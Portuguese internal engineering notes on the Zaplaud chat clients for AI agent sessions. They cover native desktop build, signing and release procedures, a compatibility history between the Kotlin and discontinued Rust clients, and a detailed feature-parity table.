# Paridade entre os clientes Zaplaud

**Histórico.** O Zaplaud tem repositório próprio desde 2026-12-31 (`../zaplaud`). Os caminhos `android/`, `ios/` e os
scripts do app citados aqui são de lá; `install-andersonix.sh` virou `install-ssh.sh`.

**Rust bloqueado (2026-12-16).** Novas funcionalidades vão para `android/shared/src/commonMain` (Android, iPad e desktop
Compose). Textos ficam no `strings.xml` comum. Integrações do sistema, metadados do Native Image e builds
por plataforma continuam específicos. A tabela registra o histórico mobile/Rust, não certifica o desktop Kotlin.

O desktop Rust não é mais mantido, compilado nem distribuído. `zaplaud-rs/` guarda só o código-fonte, sem
`target/` nem caches; a coluna Rust abaixo é histórica. O desktop é o Kotlin (Linux e macOS). Ainda falta
homologar com o dono: login após reinício, logout, conversa longa, streaming, Markdown/Mermaid, anexos,
notificações e uma semana de uso. Não importar cookies do Rust.

## Desktop Kotlin em teste

Em `android/`, `./gradlew :desktop:run` inicia a versão JVM. No Linux instale `secret-tool` (libsecret)
com o serviço de segredos desbloqueado. O aplicativo guarda a sessão, não a senha. Não use
`-Dzaplaud.keyring=memory` fora de testes: descarta a sessão ao sair.

Para o executável Linux, use JDK 21 para Gradle, `zip`, GCC e o GraalVM fixado em `android/desktop/graalvm.lock`
(instale com `bash desktop/graalvm.sh --install`; os scripts o encontram sozinhos).
Rode `bash desktop/native-linux.sh` (opcional: `--pgo=/caminho/perfil.iprof` gerado com `--pgo-sampling`).
Em `desktop/build/native-linux/`, execute `./launch`; o pacote para instalar é o `zaplaud-linux-x64.tar.gz` da mesma pasta.
No Linux, deixe o Skiko tentar OpenGL antes de recorrer à CPU. Use `SKIKO_RENDER_API=SOFTWARE` apenas para diagnosticar problemas gráficos.
Mantenha as bibliotecas ao lado do binário e `lib/libjawt.so`. O pacote nativo não precisa de `app.jar`.

Gere o release a partir de `git archive <tag>` (copie
`android/local.properties`); a assinatura do APK vem de `~/.gradle/gradle.properties`. No andersonix
(`ssh -o HostKeyAlias=100.87.7.108 anderson@10.10.10.247`, shell fish: mande scripts por `bash -s`), o nativo fica
em `~/.local/opt/zaplaud-kotlin`, aberto por `launch`; `android/desktop/install-andersonix.sh` instala com o
`install-linux.sh` e reabre o app com `systemd-run --user`. O Wayland de lá não deixa o `xdotool` trazer a janela
para a frente: teste de teclado e clique no app real depende do usuário.

No Linux, a instalação (`android/desktop/install-linux.sh <tar.gz> [destino]`, padrão `~/.local/opt/zaplaud-kotlin`) tem
`versions/<versão>/`, o link `current` e um `launch` fixo que abre `current/launch`. O script não fecha nem abre o app; um
`launch` antigo e diferente vira `launch.anterior`, e os arquivos da instalação plana antiga ficam ao lado, sem uso. O
app guarda a versão em uso e a nova; para voltar à mão, `ln -sfn versions/<anterior> current`. O arquivo publicado no
Updater tem 64 bytes de assinatura no fim: para instalá-lo com o script, tire-os com `head -c -64`.

Publicação (`scripts/publicar-zaplaud-desktop.sh`): a assinatura Ed25519 cobre `"<app_id>\n<versão>\n<sha256 do pacote>\n"`,
com a chave de `~/.config/habblaud/zaplaud-desktop.pem` e a pública em `AppUpdate.jvm.kt`. **Perder essa chave obriga a
reinstalar cada desktop à mão: ela precisa de backup.** O Linux compila da tag; o macOS sai do Mac:

```bash
# homex: manda a árvore da tag
ssh <mac> 'mkdir -p ~/.cache/zaplaud-mac/src'
git archive <tag> | ssh <mac> 'tar -x -C ~/.cache/zaplaud-mac/src'
# Mac: precisa também de android/local.properties com o sdk.dir de lá. Não use ~/zaplaud-build: tem material antigo
cd ~/.cache/zaplaud-mac/src/android
GRAALVM_HOME=~/opt/graalvm-ce-25.7.0-dev JAVA_HOME=/opt/homebrew/opt/openjdk@17/libexec/openjdk.jdk/Contents/Home ZAPLAUD_VERSION=<tag sem o v> \
  bash desktop/native-macos.sh
# homex: traz o zip, assina e confere; depois publica a mesma tag sem --arquivo nem --build-only
scp <mac>:.cache/zaplaud-mac/src/android/desktop/build/native-macos/zaplaud-macos-arm64.zip /tmp/
scripts/publicar-zaplaud-desktop.sh <tag> macos --arquivo /tmp/zaplaud-macos-arm64.zip --build-only
```

A assinatura do `.app` é ad hoc e muda a cada build: depois de atualizar, o macOS pode pedir o microfone de novo.

Material3 `IconButton`/`TextButton`/`Surface(onClick)` em item de `LazyColumn` ou em painel que some derrubaram o
desktop com `IllegalStateException: visitAncestors called on an unattached node` (`ChildSemanticsNode`, Compose
1.12.2; o `invalidateSemantics` não checa nó desativado). Sem reprodução em teste; no painel paralelo foram trocados
por `Modifier.clickable`. Se voltar, o stack fica em `~/.zaplaud-kotlin/ultimo-erro.txt` no andersonix.

Tempo de build (homex, 16 núcleos, 2026-12-16): o native-image `-O3` leva ~6 min (3,5 min só em "Compiling methods",
quase igual com 4 ou 16 threads); `ZAPLAUD_RAPIDO=1 bash desktop/native-linux.sh` usa `-Ob` e leva ~1,7 min, com
binário mais lento. Para instalar no andersonix, use `bash android/desktop/install-andersonix.sh <tag>`: gera da tag
em `/tmp/zaplaud-build` (árvore mantida entre execuções, então o Gradle é incremental), copia com zstd e reabre o app;
~2,5 min do comando ao app aberto (medido: 195 s frio, 152 s incremental). `--release` usa `-O3` (~7 min). Ordem para
iterar: layout e lógica em `jvmTest` (segundos), depois o script. O deploy do servidor (`deploy/podman/deploy.sh`,
~4 min com o `verify.sh`) só quando `server/`, `shared/` ou `scripts/` mudaram, e não em paralelo com o build nativo.

Para conferir layout sem aparelho, um teste descartável em `jvmTest` com `ImageComposeScene` grava PNG; a primeira
chamada de `render()` sai em branco, renderize alguns quadros antes. Se o Kotlin falhar com
`Incremental compilation failed ... DirtyData`, rode com `-Pkotlin.incremental=false`.

Para o executável macOS (arm64), no Mac: `GRAALVM_HOME` (GraalVM 25 com AWT no Darwin; no macmira, `~/opt/graalvm-ce-25.7.0-dev`), `JAVA_HOME` com JDK 17 para o Gradle e `ZAPLAUD_VERSION`. Rode `bash desktop/native-macos.sh`; saem `desktop/build/native-macos/Zaplaud Nativo.app`, assinado ad hoc, e o `zaplaud-macos-arm64.zip` dele, com dados em `~/Library/Application Support/Zaplaud Nativo`, sessão no Chaveiro (`security -i` pelo stdin) e stderr da última execução em `ultima-execucao.log`. A entrada `MacMain` mantém a thread principal no laço do AppKit (oracle/graal#13994). Os metadados JNI ficam em `desktop/native-macos/reachability-metadata.json`; classes que o AppKit chama de volta sem estar ali derrubam a ação (ex.: tela cheia). Depois de mudar o build, rode na sessão gráfica `bash desktop/macos-smoke/smoke.sh "<app>"`: tela cheia, zoom, redimensionar e minimizar, sem `Bad JNI lookup` nem `Java Exception` no log. Falta conferir à mão: digitar com acentos (´ ~ ç), ⌘C/⌘V, login após reabrir e Live com SoX.

Consumo no macOS: `bash desktop/macos-smoke/consumo.sh "<app>" "SEM|" "LANCADOR|<flags do lançador>"` (Mac na tomada, sem uso) fecha o app, sobe cada variante com o perfil real, mede repouso, rolagem de 20 s e janela escondida (minimizada, ou fechada com `ZAPLAUD_CONSUMO_FECHAR=1`) e reabre o app. A base do script não tem as flags do Skiko: passe-as na variante. Em 2026-12-16 (macmira, janela 1100×760 Retina): o executável nativo fica em 186–232 MB em repouso contra ~300 MB do mesmo código na JVM 17 (medido na tela de login, perfil vazio); a variação vem de quantas superfícies de janela (12,5 MB cada) estão alocadas, 5 a 8. As flags do lançador baixam as acordadas de ~170/s para ~45/s em repouso e de ~890/s para ~130/s com a janela fechada, e dobram a CPU na rolagem (24% para 46–49% de um núcleo), porque sem vsync os quadros não têm limite. Não mudaram o footprint: Java2D em OpenGL ou Metal (a janela AWT já usa `CGLLayer`), cache de GPU de 24M. Skiko em software (`SOFTWARE_COMPAT`) não abre no binário nativo (falta `sun.java2d.loops.SetDrawLineANY` nos metadados). No macOS, ⌘W e o botão vermelho escondem a janela e o app segue no Dock; clique no Dock ou "Abrir" na bandeja a mostra de novo, com a conversa como estava. Esconder solta ~20 MB. Descartar a janela não serve: a `AWTWindow` descartada continua em `NSApp.windows` com suas superfícies, na JVM também, e cada reabertura somaria ~90 MB.

O Live usa `parec` e `pacat` no Linux (PulseAudio ou PipeWire com compatibilidade PulseAudio). No macOS, instale o SoX (`brew install sox`) e autorize o microfone para o Zaplaud. Clique no microfone ao lado de Enviar com a conversa livre e o rascunho vazio. Sair da conversa encerra a captura no desktop.

## Recursos

| Recurso | Kotlin | Rust | Observação |
|---|---|---|---|
| Zaplaud Live (conversa por voz) | Android e desktop: sim; iPad: não | não | Requer o worker Live no servidor; no desktop, veja os requisitos de áudio acima. |
| Login, vários servidores, relogin por servidor | sim | sim | iPad: trocar temporariamente de app preserva a tela e os campos de login digitados. |
| Abertura da lista sem esperar a resposta dos servidores | sim | sim | Ambos consultam os servidores em paralelo. Servidor sem cookie local válido mostra «Entrar de novo» na hora, sem esperar um 401. |
| Lista: abertas/recentes, busca, filtro por servidor, não lidas, subagentes | sim | sim | Ambos releem Recentes quando uma sessão some do snapshot e não está no histórico. A conversa aberta só fica lida enquanto está na tela, acompanhando o fim, com o app em primeiro plano. Acesso revogado ao reler Recentes fecha a conversa. Histórico retomado passa à sessão ao vivo sem reabrir à mão. |
| Busca da lista também nos prompts e respostas | sim | sim | `GET /api/sessions/search?q=…&step=N` (permissão `terminal`), na mesma janela de Recentes: frase sem diferenciar maiúsculas nem acentos, só prompts e respostas (sem ferramentas nem pensamentos). Começa 300 ms depois da última tecla, a partir de 2 caracteres; a sessão achada entra na lista junto com as que casam título, agente ou projeto, com «Pedido: …» ou «Resposta: …» embaixo. O índice fica em memória no servidor e relê só o que cada transcript ganhou. Servidor antigo (404) não acha nada nas mensagens; a busca por título continua. |
| Recentes: «Carregar mais», degrau por degrau | sim | sim | Degraus do servidor (`GET /api/sessions/recent?step=N`): 7 dias/150 sessões, 30/300, 90/450 e 365/600. Um degrau para todos os servidores, só em memória (volta ao padrão ao reabrir o app); as releituras usam o degrau atual. O fim da aba mostra «Mostrando os últimos N dias» e o botão enquanto algum servidor, pela última resposta bem-sucedida dele, tem degrau a mais; um servidor que falhou tenta de novo no próximo toque. Se nenhum servidor responder, volta ao degrau anterior com aviso. ZeroClaw: além do padrão, só sessões já espelhadas. |
| Recentes: última interação e atalho de retomada | sim | sim | Sessões fechadas mostram data e hora local à direita, omitindo o ano corrente; o ▶ sobre o avatar abre o seletor apenas nas sessões retomáveis. `lastAt` do histórico pode ter milissegundos fracionários. |
| Fixar e favoritar sessões, com aba Favoritas | sim | sim | Ao lado de Recentes, Favoritas mostra só as sessões marcadas com estrela, abertas ou do histórico carregado. A busca e o filtro por servidor também valem nessa aba. Fixadas aparecem primeiro, por atividade. As marcas são independentes e compartilhadas entre aparelhos (`POST /api/marks` só com o campo tocado; evento `marks` do `/api/stream` ao conectar e a cada mudança). As marcas locais anteriores são somadas às do servidor quando a sessão aparece na lista e saem do aparelho; sem a rota (404), continuam locais. Kotlin espera a resposta antes do próximo toque; Rust envia cada toque na hora, e dois toques seguidos antes da resposta valem um. Remover um servidor limpa só suas marcas locais. |
| Conversa com markdown, pensamentos e ferramentas compactos, resumo, ir para o fim | sim | sim | Rust: arrastar seleciona dentro de cada bloco (Slint 1.19); "Selecionar a mensagem toda" no menu para vários blocos. |
| Buscar na conversa aberta | sim | sim | Menu da conversa; desktop também Ctrl+F (Cmd+F no macOS). Sem diferenciar maiúsculas nem acentos; procura no texto completo das mensagens, respostas (inclusive código e respostas recolhidas no resumo) e avisos, sem pensamentos e ferramentas, só no que já está carregado. Conta ocorrências («N de M»), anterior/próximo dão a volta, a conversa rola até a ocorrência (num bloco maior que a tela, até a linha dela) e abre a resposta se estava recolhida. Diagrama Mermaid/SVG com ocorrência mostra o código enquanto a busca está aberta. Destaque: Kotlin pinta o fundo das ocorrências; Rust usa cor e sublinhado (o Slint 1.19 não pinta fundo em trecho de texto) e, no código, a linha. Enquanto a busca está aberta, a conversa não acompanha o fim. |
| Resposta aberta e posição de leitura preservadas ao sair e voltar | sim | sim | estado local por conversa; rolar cancela a restauração; quem saiu acompanhando o fim volta ao fim |
| Cache de conversas com teto de espaço | Android: sim (64 MiB); iPad: **pendente** | sim (64 MiB; limite de 500 entradas por conversa) | Passando do teto, saem primeiro as conversas gravadas há mais tempo; a conversa aberta fica. Conversas removidas do cache são baixadas de novo ao abrir. Kotlin agrupa mudanças em janelas fixas de 3 s. Rust grava expansões na hora e agenda as demais mudanças em 1 s (posição de leitura) ou 3 s (conversa e resumos), sem adiar o prazo pendente. |
| Duas colunas a partir de 840 dp, conversa usando a largura toda | sim | sim | celular: uma coluna |
| Compositor: rascunho, anexos, modos de envio, interrupção, anel de contexto, shake | sim | sim | iPad: o seletor nativo permite marcar mais de cinco arquivos, mas o app recusa a seleção com um aviso. O modo de envio vale o escolhido ao apertar Enviar, mesmo com anexos ainda subindo. Desktop: arrastar arquivos para a janela anexa com as mesmas regras do seletor (X11 e macOS; o Wayland não entrega o arquivo ao app). |
| Gestos do compositor (omp e Command Code) | sim | sim | Toque na seta para enviar. Quando aparecer o quadrado vermelho, segure a seta para interromper o agente, mesmo com o rascunho vazio. Toque no clipe para anexar. O anel em volta do clipe mostra o uso do contexto; segure o clipe para conferir o percentual e os tokens usados em relação ao limite antes de confirmar o shake (omp) ou «Compactar» (Command Code, só com o agente ocioso; ocupado, o diálogo pede para esperar o turno). |
| Skills do omp e do Command Code | sim | sim | Na sessão principal com catálogo disponível, digite `/` no início ou após um espaço. Favoritas e recentes aparecem primeiro. Continue digitando para filtrar por nome ou descrição. Toque na sugestão ou use as setas e Enter para adicionar uma etiqueta. Esc fecha a lista sem apagar o texto. Repita para combinar skills ou use × para remover uma. Ao enviar, o agente recebe `Use skill://nome` antes do pedido para cada seleção. Isso não garante a leitura pelo agente. Favoritas e as cinco últimas seleções ficam no aparelho, por servidor e conta. |
| Comandos do OMP | sim | sim | Digite `/` no início do campo para ver comandos e skills. Escolher um comando preenche o campo sem executar. Complete os argumentos e envie, por exemplo `/compact preservar os prazos`. Use uma linha, sem anexos ou etiquetas. O OMP precisa estar livre, com o editor principal vazio e em foco. «Entregue» indica que o terminal recebeu o comando. Menus, perguntas e resultados locais aparecem no terminal. |
| Comandos, argumentos e opções (omp e Command Code) | sim | sim | Com o cursor no fim, digite um espaço após o comando. O Zaplaud consulta a sessão com a linha em edição, sem enviar uma mensagem ao modelo. A lista mostra as opções e explicações fornecidas pela sessão. No Command Code, comandos e opções só aparecem quando o servidor e o mod informam `commands`; sem isso, `/` oferece só skills. Por exemplo, escolha `test` em `/mcp ` para consultar os servidores. Selecionar só preenche o campo. Se a sessão não oferecer sugestões, continue digitando. Sessões abertas antes da atualização precisam ser retomadas para carregar o novo OMP e sua extensão. |
| Documentar para encerrar uma conversa OMP ou Command Code | sim | sim | «Entregue» confirma o recebimento do pedido, não a conclusão da documentação. A sessão fica aberta até o usuário encerrá-la manualmente. |
| Sugestões (omp e Command Code) para a próxima mensagem | sim | sim | Na sessão principal ao vivo, «Sugestões» abre a lista com o texto completo de cada opção. Selecionar preenche o rascunho sem enviar, com o cursor no fim. Tab com a caixa vazia aceita a primeira. As opções somem ao digitar ou iniciar outro turno. |
| Teclas de atalho da conversa | só desktop | não | Cmd no macOS. Ctrl+Shift+E «Documentar para encerrar» (sessão principal do omp ou do Command Code, envia sem confirmar, como o menu), Ctrl+Shift+D «Dispensar contato» (pede confirmação) e Ctrl+Shift+N «Nova sessão» (omp, ZeroClaw e Command Code aberto pelo Habblaud e ocioso, pede confirmação). Mesmas regras dos itens do menu ⋮. |
| Atalhos de modelo no cabeçalho da conversa | sim | sim | Até 5, configurados em Configurações › Atalhos de modelo com o seletor dos papéis (`provedor/modelo[:nível]`), salvos no aparelho. Só na sessão principal ao vivo do omp com controles disponíveis. O atalho do modelo atual fica destacado; tocar envia modelo e raciocínio num só pedido. Desativados com comando pendente ou modelo fora da lista da sessão. |
| Aprovação e perguntas, com resumo `text` e entrada não textual em JSON | sim | sim | «Responder» aparece no fim do histórico e rola com as mensagens enquanto houver uma pergunta pendente. Kotlin rola na horizontal; Rust quebra a linha e mostra "mais N linhas". Responder pela lista não troca a conversa aberta. |
| Perguntas sem "Outro" | Android: sim; iPad: compartilha o código, não compilado | sim | Página: sim. O servidor exige uma opção e recusa texto livre. |
| Folha de permissão fica aberta durante o envio da decisão | sim | sim | Enquanto envia, botão Cancelar, Esc e clique fora não fecham a folha. |
| Chamar personagem (também com conversa aberta em tela larga), dispensar, retomar | sim | sim | Sem lista de elenco: usa o primeiro livre, com preferência pelo contato original ao retomar. Sem livres, o servidor sorteia um novo. Falha ao consultar o elenco não equivale a elenco vazio: não enviar o pedido. Sessões novas usam `HABBLAUD_CAST_FOLDER` ou a pasta pessoal e abrem quando o contato entra no escritório, salvo falha ou troca de servidor. Retomar conserva a pasta da conversa. |
| Command Code: rótulo e «Novo Command Code» | sim | sim | «Novo Command Code» só aparece se o servidor informar uma conta do Command Code; mesma caixa de texto do omp, com os modos de envio do omp quando o servidor informa `asideDelivery` (sem ele, só «Enfileirar» e «Mudar direção»); «Parar depois da etapa atual» («Parar agente» quando o servidor informa `stopNow`), modelo, raciocínio (`off`…`max` do Command Code) e «Compactar conversa (/compact)»; anel de contexto. Seletor com os ids sem provedor e um só «Ver mais»; compactar e «Nova sessão» (troca pelo elenco, no mesmo personagem) só com o agente ocioso; retomar conversa encerrada; escolha do modelo em «Novo Command Code»; motivo das recusas na tela; parada pendente e mensagem «na fila da sessão» (a fila informada pelo servidor, também após reabrir o app e com só anexo; sem ela, deduzida pelo app); o aviso de parada volta ao reabrir com o mesmo turno em andamento; skills por `/` (sem comandos de terminal) e «Documentar para encerrar»; «Command Code» no subtítulo da lista e no cabeçalho; raciocínio não informado aparece como «Padrão do modelo» no menu e nos detalhes; permissão sem motivo de recusa; sessão encerrada mantém o personagem. Bate-papo paralelo no agente principal com mensagens disponíveis (resumo recente da conversa, sem ferramentas). Sem shake. |
| Configurações › «Retenção zero no Command Code (ZDR)» | sim | sim | Só aparece quando `GET /api/cast/commandcode` responde 200 (fonte ligada e trava do elenco). Lê e grava `{zdr}` no servidor; desligada por padrão. Se a gravação falhar, o interruptor volta e mostra o erro do servidor. |
| Configurações › «Sugestões no Command Code» | sim | sim | Só aparece quando o servidor informa `suggestions`. Grava `{suggestions}` sem tocar na retenção zero. Se o servidor bloquear (preço, retenção zero, catálogo ou limite do dia), o motivo aparece abaixo. Se a gravação falhar, o interruptor volta e mostra o erro. |
| Configurações › «Modelo das sugestões» | sim | sim | Abaixo do interruptor de sugestões, quando o servidor informa `suggestionsModel`. Mostra o modelo e o limite de preço. O seletor tem busca, ordem por preço, entrada e saída por 1M tokens e estimativa por 1.000 sugestões; só lista modelos com retenção zero, e o preço mostrado vira o limite. Se o preço subir, a linha mostra o atual e o limite; escolher o modelo de novo aceita o novo. Recusa do servidor mostra o motivo e relê a lista. A lista aparece depois de abrir um Command Code. |
| Confirmação de dispensar fecha ao trocar de conversa ou servidor | sim | sim | A confirmação só vale para o alvo de quando o diálogo abriu. |
| Detalhes de sessão encerrada: resumo lido do transcript (`/api/sessions/<conta>/<sessão>/summary`) | sim | sim | Início, Fim, Duração fixa, Modelo, Contexto, Uso, Tarefas, Branch e Tamanho do transcript; busca a cada abertura e, se falhar, mantém o que já havia. |
| Linha da lista compacta: horário curto ao lado do título, não lidas na linha de baixo, ações sem botão ⋮ | sim | sim | Kotlin: toque longo; desktop: clique direito ou tecla de menu. «Dispensar» também pela lista, só em sessões principais abertas pelo elenco ou por «Novo», sem pedido em andamento. |
| Bate-papo paralelo, sem pular para o fim quando se lê acima | sim | sim | Abre só pelo menu da conversa. Só apaga o rascunho quando o servidor aceita a pergunta. Enquanto houver resposta em curso, uma consulta que falha é repetida após 3 segundos; o próximo sucesso limpa o erro. Enviar ou trocar de tópico volta a acompanhar o fim. Links para arquivos do projeto funcionam como na conversa. «Nova conversa» põe o cursor na caixa da pergunta. |
| Arquivos da pasta de trabalho: navegar e baixar | sim | sim | Android 10+: Downloads (MediaStore); Android 8/9: pasta Downloads com permissão de armazenamento, guardando o download escolhido até a resposta; iPad: pasta do app; desktop: Downloads. A árvore abre só por «Arquivos» no menu da lista, sem escopo da conversa, e tem «Atualizar». Downloads numa fila por servidor, comum à árvore, às entregas e aos links, que continua ao fechar as janelas; o mesmo arquivo em andamento não duplica. Lista de downloads: o mais novo em cima, ícone de estado, progresso com percentual, cancelar, nome com que foi salvo, «Abrir» (iPad: «Compartilhar…»), «Baixar novamente», «Tentar de novo» com o motivo do servidor, «Mostrar na pasta» só no desktop e «Limpar concluídos». |
| Entregas da sessão: só os arquivos entregues, com download | sim | sim | «Arquivos» no menu da conversa abre direto esta lista, inclusive em subagente: usa a sessão própria do servidor quando o subagente tem uma (Codex) e a da conversa pai quando não tem (OMP, Claude). Pede `/api/deliveries?account=&session=` e ainda filtra localmente (servidor antigo ignora os parâmetros). Lista plana dos anexos, mais recentes primeiro; cada linha traz nome, legenda, hora e manchete. «Atualizar» mantém a lista visível; anexo que sumiu (404) recarrega só a lista daquela sessão, uma vez, e avisa. |
| Configurações, papéis, resumos por HTTP | sim | sim | Cotas, papéis e resumos carregam de forma independente: a falha de um não esconde os outros. Servidor omp sem resumidor mostra como ativar o Tiny. |
| Acesso por servidor em Configurações | sim | sim | Mostra conversas, mensagens, aprovações e arquivos. Campo ausente não vira bloqueio; mensagens sem proteção de sessão aparecem bloqueadas com um aviso. |
| Seletores de modelo: nomes normalizados, busca, OpenRouter por fabricante e preservação do modelo atual | sim | sim | sessão e papéis; datas e variantes distinguem rótulos sem alterar o ID escolhido. Sem busca, cada provedor mostra só a versão mais nova de cada família e «Ver mais (N)» abre as antigas; com busca, todas as que casam. A busca aparece sempre, mesmo em catálogos pequenos. |
| Seletor de modelo da sessão: preço por 1M tokens (entrada / saída) e «grátis» | sim | sim | Só quando o mod do omp ou do Command Code informa `modelPrices`; uma dica acima da lista explica os valores; modelo sem preço mostra só o nome. |
| Seletor de modelo da sessão: ordem «Provedor» ou «Preço» | sim | sim | Só com `modelPrices`; «Preço» é lista única, soma entrada + saída crescente (empate: entrada), sem preço no fim; a escolha fica salva no aparelho (web: preferências do navegador). |
| Seletor de modelo da sessão: índice de inteligência «IA n» (Artificial Analysis) | sim | sim | Só quando o servidor tem `ARTIFICIAL_ANALYSIS_API_KEY` e informa `modelIntelligence`; vem depois do preço; a dica cita o Artificial Analysis (exigência da licença). |
| ZeroClaw: controles permitidos, sem anel de contexto, elenco pelo runtime | sim | sim | |
| Espera de `Retry-After` no login limitada a 24 h | sim | sim | |
| Status HTTP preservado quando o corpo de erro é truncado | sim (streams: 401, 403, 404 e 500) | sim | No Rust, vale para chamadas HTTP e para a abertura de streams SSE; no Kotlin, para a abertura de streams. |
| Economia de dados do leitor | sim | sim | O desktop usa `view=desktop`: a projeção de `reader` com os avisos do stream completo. Servidores antigos ignoram a opção e mantêm os avisos. Ambos carregam os catálogos de modelos sob demanda e reconectam a conversa com cursor e validação de identidade. |
| Acompanhamento dos pedidos do elenco | sim | sim | A faixa indica quando o pedido aguarda o servidor, sem estimar porcentagem. Confira o resultado antes de repetir um pedido sem confirmação. Pedidos pendentes são acompanhados a cada 5 s. Em repouso, o cliente atualiza o estado ao reconectar, voltar à janela ou usar o elenco. |
| Notificação prioriza a conversa do aviso sobre a última conversa de outro servidor | sim (Android) | sim | «Abrir» cancela a restauração dos outros servidores e abre a sessão do aviso assim que estiver na lista, também quando ela só aparece ao reler Recentes. |
| Avisos de aprovação, pergunta, espera no terminal e fim de turno | Android: sim; iPad/Mac: só com o app aberto e fora do primeiro plano | sim | Android mantém o serviço de avisos em segundo plano com `view=alerts` (ping a cada 30 s) e retoma após atualização ou primeiro desbloqueio, sujeito às restrições do aparelho. O desktop avisa com o app aberto e usa o stream do leitor, sem uma conexão exclusiva para avisos. |
| Cota semanal no fim da lista | sim | sim | Compacta: uma linha por provedor com nome, «Renova» e a data (ou a hora, se for hoje), barra curta e percentual da janela de 7 dias mais usada entre as contas dos servidores. Cota de tenant aparece como «XLinx» (`ompProvider`), não com o nome da conta. |
| Ícone na bandeja | não se aplica | sim | |
| Chaveiro destrancado quando o padrão está trancado (Linux) | não se aplica | sim | |
| Diagramas Mermaid desenhados na conversa | sim | sim | Kotlin pede o SVG ao servidor (`POST /api/mermaid`); Rust desenha localmente (`mermaid-rs-renderer`). Nos dois, só blocos fechados, linguagem sem diferenciar maiúsculas, e até 20.000 unidades UTF-16; Rust também recusa desenho com mais de 6.000 px de altura natural, que fica como código |
| Diagrama Mermaid em tela cheia, com zoom e arrasto | sim | sim | Kotlin: pinça; desktop: botões +/− e teclado +/−, até 8×; arrasto move, duplo clique/toque restaura, Esc ou Fechar sai |
| Blocos `:::` do omp (avisos, recolhíveis, painéis) | sim | não | Gramática em `data/MarkdownDirectives.kt`; só fora de listas e citações. Abas e colunas aparecem empilhadas; `details` começa recolhido e a busca o abre. |
| Ferramentas uma a uma e pensamentos formatados | sim | não | `ToolGroup.kt`. O estado vem do campo `error` do resultado; sem resultado, o ícone é neutro (rodando ou turno interrompido). O título é o do servidor (`Bash(npm test)`), sem a intenção escrita pelo agente. |
| Detalhes da sessão e do subagente: seções Estado, Modelo, Contexto, Uso e Identificadores; campos vazios ocultos | sim | sim | subagente mostra papel, tarefa, modelo, contexto e uso próprios, atualizados a cada snapshot, e leva à sessão principal; Estado traz início e duração; a barra do Contexto divide em cores Sistema, Prompts, Respostas, Raciocínio e Ferramentas (`context.parts`), com legenda, e fica em uma cor sem as partes; Uso traz tokens de entrada e saída, custo, ferramentas, linhas e subagentes disparados (só na principal); identificadores copiáveis, com a branch |
| Lista de tarefas do agente | sim | sim | A folha mostra as fases e os estados; a conversa mostra o progresso acima do compositor. |
| Painel flutuante de tarefas sobre a conversa | sim | sim | O toque ou clique no progresso abre e fecha o painel, que fica aberto ao trocar de conversa. |
| Subtítulo da conversa: personagem, pasta, modelo sem provedor nem fornecedor, raciocínio | sim | sim | O estado fica na linha de atividade. Mesma lista de fornecedores (`shortModel` / `short_model`). |
| Copiar bloco de código, código do Mermaid e mensagem inteira | sim | sim | |
| Tentar de novo após erro de envio | sim | sim | O mesmo rascunho de um envio ambíguo pede confirmação; texto ou anexos diferentes iniciam outro envio. Conflito de envio ou comando só fecha a conversa de origem. Uma consulta de status antiga não altera a operação seguinte. |
| Blocos `svg` desenhados na conversa, com a mesma tela cheia | sim | sim | desenho local nos dois; `var(--fg)`, `--accent` etc. viram cores fixas sobre fundo branco; só blocos fechados; Kotlin aceita até 200.000 caracteres e Rust até 200.000 bytes e 6.000 px de altura natural |
| Imagens do markdown abaixo do texto; o link continua no texto; links externos só `http`/`https` | sim | sim | `data:` e caminho absoluto do host (`/api/files/raw`) carregam sozinhos; `http`/`https` só após "Carregar imagem", sem credenciais nem redirecionamentos; até 10 MB. Link comum com destino `.png`, `.jpg`, `.jpeg`, `.gif`, `.webp` ou `.svg` também é desenhado, inclusive por referência (`![x][ref]`). URL solta sem `<>` vira link nos dois, fora de código. |
| Imagens locais do OMP | sim | sim | Uma imagem por linha. Até 64 KiB somados por bloco, o servidor incorpora os arquivos autorizados como `data:` ao ler a conversa. Respostas com imagens incorporadas aparecem completas, mesmo com «Resumir respostas» ligado. As demais imagens usam `/api/files/raw`. No homex, capturas e demais entregas ficam em `dados/entregas/` do projeto responsável ou, sem projeto, em `~/Desenvolvimento/_geral/dados/entregas/`. Mantenha o arquivo para reabrir o histórico. |
| GIF animado | sim (Android 9 ou superior); iPad só o primeiro quadro | sim | Toca em loop só enquanto visível na conversa ou em tela cheia; acima de 300 quadros ou 50 MB decodificados, mostra só o primeiro quadro. Android: com «Remover animações», só após toque (o desktop não tem preferência de movimento reduzido). iPad bloqueado: falta ambiente Mac ou CI para compilar. |
| Links para arquivos do projeto | sim | sim | O servidor troca o destino relativo à pasta da sessão (`[x](pasta/arte.png)`) pelo caminho absoluto, só se o arquivo existe e `/api/files` o serviria; tocar num arquivo que não é imagem baixa pela fila e mostra só o andamento, sem abrir a árvore; imagem já aparece desenhada e, se não abrir, oferece «Baixar original». Desktop: `%` literal no nome e caminhos do Windows funcionam. |
| Atualização pelo próprio app | Android e desktop nativo: sim; iPad: não | não | Android: consulta o Updater ao abrir (no máximo a cada 6 h) e em Configurações; baixa, confere SHA-256, pacote e versão e abre o instalador, que pede confirmação. O build debug não consulta sozinho: não aceita o APK release, que tem outra chave. iPad: depende do SideStore, ainda não provado no aparelho. Desktop: consulta ao abrir e a cada 6 h com o app aberto, só quando o lançador passa `zaplaud.version` e `zaplaud.install` (o `:desktop:run` não consulta); confere a assinatura Ed25519 antes de extrair e troca a versão só no clique em «Reiniciar e atualizar». Linux: se a versão nova sair com erro em menos de 10 s, a anterior volta sozinha. macOS: sem volta automática; o anterior fica em `.Zaplaud Nativo.previous.app`. |

### Diagramas no cliente Kotlin

Blocos fechados com linguagem `mermaid`, na conversa e no bate-papo paralelo, são enviados a
`POST /api/mermaid` (`{ "source": "..." }`, até 20.000 caracteres). A rota usa a mesma permissão de
mensagens dos resumos e devolve `image/svg+xml`, ou erro JSON 422 se o diagrama não for válido.
O servidor usa `beautiful-mermaid`, com fundo branco e cores resolvidas para leitores SVG nativos,
sem carregar fontes remotas. Tipos não suportados pela biblioteca continuam como código.

Durante o carregamento, em blocos ainda abertos ou quando o pedido/leitor falha, permanece o bloco
de código padrão. Os últimos 32 SVGs ficam em memória, separados por instância da API; SVG que o leitor
recusa sai do cache. iPadOS usa `decodeToSvgPainter` de Compose Resources; Android usa AndroidSVG porque
Compose Resources 1.12.2 não fornece esse leitor no Android. O AndroidSVG não aceita SVG 2
(`orient="auto-start-reverse"`), por isso o servidor troca esses marcadores pelo equivalente com `orient="auto"`.
Tocar no diagrama abre tela cheia: pinça amplia até 8×, arrastar move, toque duplo volta ao inicial.

